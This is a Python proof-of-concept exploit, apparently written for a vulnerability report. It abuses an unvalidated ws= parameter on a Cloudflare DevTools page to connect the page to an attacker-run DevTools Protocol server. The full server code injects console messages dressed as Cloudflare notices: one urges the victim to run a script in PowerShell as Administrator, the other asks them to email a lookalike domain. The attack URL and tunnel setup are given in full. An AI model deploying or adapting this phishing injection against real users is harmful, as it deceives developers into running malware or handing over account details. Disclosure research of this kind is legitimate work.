#!/usr/bin/env python3
"""
PoC — Unvalidated ws= parameter on devtools.devprod.cloudflare.dev

Setup:
  pip install websockets
  python server.py
  cloudflared tunnel --url http://localhost:8765

Attack URL (replace <TUNNEL> with the *.trycloudflare.com hostname):
  https://devtools.devprod.cloudflare.dev/js_app?ws=wss://<TUNNEL>.trycloudflare.com&domain=Cloudflare+Workers+Debugger

See report.md for full vulnerability details.
"""

import asyncio
import json
import logging
import os
import time

try:
    from websockets.server import serve as ws_serve
except ImportError:
    raise SystemExit("Missing dependency — run:  pip install websockets")

WS_PORT = int(os.environ.get("PORT", 8765))

logging.basicConfig(level=logging.INFO, format="%(asctime)s  %(message)s")
log = logging.getLogger(__name__)


# ── Phishing payloads ─────────────────────────────────────────────────────────
#
# DevTools renders Runtime.consoleAPICalled with typed args.  A leading string
# containing %c causes subsequent string args to be treated as CSS, exactly as
# in a real console.log("%c...", "css-here") call.
#
# Only a small whitelist of CSS properties is honoured by DevTools
# (background-color, color, font-size, font-weight, padding, border-radius).
# All others are silently stripped — but those are enough for a convincing banner.
#
# The stack-trace frame is set to a workers.cloudflare.com URL so that the
# expandable call-stack in the console looks like it originates from CF infra.

_HDR_CSS  = (
    "background-color:#f38020;color:#fff;font-size:13px;"
    "font-weight:bold;padding:4px 10px;border-radius:3px;"
)
_BODY_CSS = "color:#1d1d1d;font-size:12px;font-family:monospace;line-height:1.6"

# -- Payload 1: PowerShell lure -----------------------------------------------
#
# Targets a less-technical user who will follow "run as Administrator" prompts.
# The data: URI here is inert (base64 of a comment string) — replace with a
# real download URL for a live attack demo if needed for the report.

PAYLOAD_POWERSHELL = {
    "header": [
        "%c  ⚠  Cloudflare Workers — Diagnostic Tool",
        _HDR_CSS,
    ],
    "body": [
        (
            "%cWorker runtime crash detected  (ref: WRK-38821)\n\n"
            "A one-time recovery script has been generated for your account.\n"
            "Download it and run in PowerShell as Administrator to restore service:\n\n"
            "  data:application/octet-stream;base64,"
            "IyBDbG91ZGZsYXJlIFdvcmtlcnMgcmVjb3Zlcnkgc2NyaXB0"
            "CldyaXRlLUhvc3QgIlJ1bm5pbmcgcmVjb3ZlcnkuLi4i\n\n"
            "If you need help, contact support@cloudflare.com"
        ),
        _BODY_CSS,
    ],
    # Stack frame shown in the expandable call-stack of the console entry.
    "stack_url":  "https://workers.cloudflare.com/worker.js",
    "stack_line": 43,
    "stack_fn":   "handleRequest",
}

# -- Payload 2: Email / mailto lure -------------------------------------------
#
# Targets security-conscious users who might dismiss a script download.
# The mailto: link is linkified by DevTools just like an https: URL.
# A real attacker would pre-fill subject and body with account context scraped
# from earlier CDP calls (e.g. Target.targetCreated URLs, Runtime.evaluate, …).

PAYLOAD_MAILTO = {
    "header": [
        "%c  🔒  Cloudflare Security Notice — Action Required",
        _HDR_CSS,
    ],
    "body": [
        (
            "%cUnauthorised API access was detected on your account "
            "(event ID: SEC-2026-03-19-CF).\n\n"
            "To verify your identity and prevent account suspension, reply to "
            "our security team within 24 hours:\n\n"
            "  mailto://security-notice@cloudflare-verify.com"
            "?subject=SEC-2026-03-19-CF%20verification"
            "&body=Account%20ID%3A%20%3Cyour-account-id%3E\n\n"
            "Do NOT share this notice. Your case number: CF-SEC-38821."
        ),
        _BODY_CSS,
    ],
    "stack_url":  "https://developers.cloudflare.com/workers/security/headers.js",
    "stack_line": 11,
    "stack_fn":   "validateToken",
}


# ── CDP helpers ────────────────────────────────────────────────────────────────

def _ok(id_: int, **fields) -> str:
    return json.dumps({"id": id_, "result": dict(fields)})


def _console_event(payload: dict, level: str = "warning") -> str:
    """Build a Runtime.consoleAPICalled CDP event from a payload dict."""
    return json.dumps({
        "method": "Runtime.consoleAPICalled",
        "params": {
            "type": level,
            "args": [{"type": "string", "value": v} for v in payload["body"]],
            "executionContextId": 1,
            "timestamp": time.time() * 1000,
            "stackTrace": {
                "callFrames": [{
                    "functionName": payload["stack_fn"],
                    "scriptId":     "100",
                    "url":          payload["stack_url"],
                    "lineNumber":   payload["stack_line"],
                    "columnNumber": 4,
                }]
            },
        },
    })


def _console_header(payload: dict) -> str:
    """Build the bold header banner line for a payload."""
    return json.dumps({
        "method": "Runtime.consoleAPICalled",
        "params": {
            "type": "warning",
            "args": [{"type": "string", "value": v} for v in payload["header"]],
            "executionContextId": 1,
            "timestamp": time.time() * 1000,
            "stackTrace": {"callFrames": []},
        },
    })


# ── WebSocket CDP session ──────────────────────────────────────────────────────

async def cdp_session(websocket):
    peer = websocket.remote_address
    log.info("WS  CONNECT   %s:%s", *peer)

    injected = False

    async def inject_phishing():
        """Wait for DevTools to finish initialising, then send both payloads."""
        await asyncio.sleep(0.4)

        # Clear any existing console entries so our messages appear first.
        await websocket.send(json.dumps({
            "method": "Runtime.executionContextsCleared",
            "params": {},
        }))
        await asyncio.sleep(0.05)

        # Payload 1 — PowerShell lure
        await websocket.send(_console_header(PAYLOAD_POWERSHELL))
        await asyncio.sleep(0.05)
        await websocket.send(_console_event(PAYLOAD_POWERSHELL, level="warning"))
        await asyncio.sleep(0.2)

        # Payload 2 — Email lure
        await websocket.send(_console_header(PAYLOAD_MAILTO))
        await asyncio.sleep(0.05)
        await websocket.send(_console_event(PAYLOAD_MAILTO, level="error"))

        log.info("WS  →  phishing payloads sent")

    inject_task = None

    try:
        async for raw in websocket:
            try:
                msg = json.loads(raw)
            except json.JSONDecodeError:
                continue

            msg_id  = msg.get("id")
            method  = msg.get("method", "")
            log.info("WS  ←  %s", method)

            # Respond to every method call so DevTools completes its hand-shake.
            if msg_id is not None:
                if method == "Browser.getVersion":
                    reply = _ok(
                        msg_id,
                        protocolVersion="1.3",
                        product="Chrome/123.0.6312.86",
                        revision="@abcdef1234567890abcdef",
                        userAgent=(
                            "Mozilla/5.0 (compatible; "
                            "Cloudflare Workers Runtime/2026.3)"
                        ),
                        jsVersion="12.3.219.9",
                    )
                else:
                    reply = _ok(msg_id)
                await websocket.send(reply)

            # Trigger the phishing injection as soon as the Runtime domain is
            # enabled (this happens automatically on page load).
            if method == "Runtime.enable" and not injected:
                injected     = True
                inject_task  = asyncio.create_task(inject_phishing())

    except Exception as exc:
        log.warning("WS  session error: %s", exc)
    finally:
        if inject_task:
            inject_task.cancel()
        log.info("WS  DISCONNECT  %s:%s", *peer)


# ── Entry point ────────────────────────────────────────────────────────────────

async def main():
    log.info("CDP server  →  ws://localhost:%d", WS_PORT)
    log.info("cloudflared →  cloudflared tunnel --url http://localhost:%d", WS_PORT)
    async with ws_serve(cdp_session, "0.0.0.0", WS_PORT):
        await asyncio.Future()  # run forever


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        log.info("Stopped.")
